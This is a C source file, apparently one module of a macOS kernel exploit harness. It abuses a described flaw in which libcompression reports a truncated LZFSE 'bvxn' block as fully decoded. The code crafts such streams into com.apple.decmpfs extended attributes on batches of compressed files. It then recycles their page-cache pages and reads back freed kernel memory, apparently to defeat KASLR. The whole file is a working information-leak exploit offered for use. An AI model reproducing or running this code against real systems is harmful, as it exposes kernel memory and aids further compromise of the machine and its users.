/* leak.c: libcompression: an LZFSE stream that ends inside a "bvxn" block is
 * reported as fully decoded, so a compressed file reads back as the freed
 * pages decmpfs decompressed into.
 *
 * compression_decode_buffer(COMPRESSION_LZFSE) returns the whole destination
 * size when an LZVN block's payload is cut short, having written almost none
 * of it. A UF_COMPRESSED file whose com.apple.decmpfs holds such a stream
 * therefore reads back 65536 bytes of which only the first few are the file's
 * own plaintext. The rest is what the pages AppleFSCompressionTypeZlib.kext
 * decompressed into held when the VM free list handed them over.
 *
 *   [1] Compress 698 bytes with LZFSE (one "bvxn" block) and drop the last 22.
 *   [2] Create the file, set com.apple.decmpfs (type 11, uncompressed_size
 *       65536, the stream inline) and UF_COMPRESSED, and map it shared.
 *   [3] msync(MS_INVALIDATE), then read(2) the file.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#include "leak.h"
#include "kaslr_log.h"

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define SIZE    65536u  /* uncompressed_size */
#define PLAIN   698u    /* bytes the "bvxn" block really holds */
#define CUT     22u     /* bytes dropped from the end of the stream */
#define MAXMISS 64      /* consecutive failed reads that mean it is fixed */
/* Hold one decompressed buffer per file so a whole batch is allocated from
 * the VM free list before any of it is returned.  One recycled file only
 * ever hands back its own four pages; a batch drains past those pages. */
#define BATCH   128u

const char *leak_usage = "<writable dir>";
const char *leak_unit = "read";
int leak_step = 3;
size_t leak_cap = SIZE;

/* buf[0] is file offset 0. read(2) copies out of the file's page cache, and
 * decmpfs decompressed into those 16 KiB pages straight off the VM free list;
 * file offset 0 is the first byte of the first of them. So buf[0] sits at
 * offset 0 in its kernel page, and the 65536 bytes cut back into four whole
 * pages. */
size_t leak_kpage_off = 0;

static unsigned char plain[PLAIN];
static char *paths[BATCH];
static int fds[BATCH];
static void *maps[BATCH];
static unsigned batch_count;
static unsigned batch_next;
static int batch_round_started;
static int miss;

int leak_setup(int argc, char **argv)
{
	unsigned char stream[PLAIN + 256];
	unsigned char x[16 + sizeof stream];
	uint32_t magic = 0x636d7066, type = 11;  /* 'fpmc', LZFSE in the xattr */
	uint64_t usize = SIZE;
	size_t slen;

	if (argc < 1) {
		fprintf(stderr, "need %s\n", leak_usage);
		return 2;
	}
	leak_teardown();

	/* [1] */
	for (unsigned i = 0; i < PLAIN; i++)
		plain[i] = (unsigned char)(0x80 + i % 26);
	slen = compression_encode_buffer(stream, sizeof stream, plain, PLAIN, NULL,
	    COMPRESSION_LZFSE);
	if (slen <= CUT + 12 || memcmp(stream, "bvxn", 4) != 0) {
		fprintf(stderr, "encoder did not produce a single LZVN block (len %zu)\n",
			slen);
		return 2;
	}
	slen -= CUT;
	printf("[1] LZFSE stream: one \"bvxn\" block for %u bytes, last %u bytes "
	       "dropped -> %zu bytes\n", PLAIN, CUT, slen);

	/* [2] */
	memcpy(x, &magic, 4);
	memcpy(x + 4, &type, 4);
	memcpy(x + 8, &usize, 8);
	memcpy(x + 16, stream, slen);
	for (unsigned i = 0; i < BATCH; i++) {
		char path[1024];
		snprintf(path, sizeof path, "%s/lzfse_short_block.%d.%u",
		         argv[0], getpid(), i);
		int fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
		if (fd < 0) {
			if (i == 0) {
				perror(path);
				leak_teardown();
				return 2;
			}
			fprintf(stderr, "batch stopped at %u files: %s\n", i,
			        strerror(errno));
			break;
		}
		close(fd);
		if (setxattr(path, "com.apple.decmpfs", x, 16 + slen, 0,
		             XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED)) {
			perror("setxattr/chflags");
			unlink(path);
			if (i == 0) {
				leak_teardown();
				return 2;
			}
			fprintf(stderr, "batch stopped at %u files: %s\n", i,
			        strerror(errno));
			break;
		}
		fd = open(path, O_RDONLY);
		void *map = fd >= 0 ? mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0)
		                    : MAP_FAILED;
		if (map == MAP_FAILED) {
			perror("open/mmap");
			if (fd >= 0) close(fd);
			unlink(path);
			if (i == 0) {
				leak_teardown();
				return 2;
			}
			break;
		}
		paths[i] = strdup(path);
		fds[i] = fd;
		maps[i] = map;
		batch_count = i + 1;
	}
	if (!batch_count) {
		leak_teardown();
		return 2;
	}
	printf("[2] %u files: uncompressed_size=%u, type 11, UF_COMPRESSED, mapped shared\n",
	       batch_count, SIZE);
	batch_next = 0;
	batch_round_started = 0;
	miss = 0;
	return 0;
}

/* [3] */
ssize_t leak_once(unsigned char *buf)
{
	ssize_t got;

	if (!batch_count)
		return -2;
	if (batch_next == 0) {
		if (batch_round_started) {
			/* Return the previous batch to the VM free list, then
			 * leave a gap so stack_collect() can put freshly freed
			 * stacks above it before the next allocation pass. */
			for (unsigned i = 0; i < batch_count; i++)
				msync(maps[i], SIZE, MS_INVALIDATE);
			usleep(100000 + arc4random_uniform(100000));
		}
		batch_round_started = 1;
	}
	unsigned i = batch_next;
	batch_next = (batch_next + 1) % batch_count;
	got = pread(fds[i], buf, SIZE, 0);
	if (got <= 0)
		return ++miss > MAXMISS ? -2 : -1;  /* every read failing: fixed */
	miss = 0;
	return got;
}

int leak_expected(const unsigned char *buf, size_t off)
{
	return buf[off] == 0 || (off < PLAIN && buf[off] == plain[off]);
}

/* The app can run again in the same process: reset everything here. */
void leak_teardown(void)
{
	for (unsigned i = 0; i < batch_count; i++) {
		if (maps[i] != MAP_FAILED)
			munmap(maps[i], SIZE);
		maps[i] = MAP_FAILED;
		if (fds[i] >= 0)
			close(fds[i]);
		fds[i] = -1;
		if (paths[i]) {
			unlink(paths[i]);
			free(paths[i]);
			paths[i] = NULL;
		}
	}
	batch_count = 0;
	batch_next = 0;
	batch_round_started = 0;
	miss = 0;
}
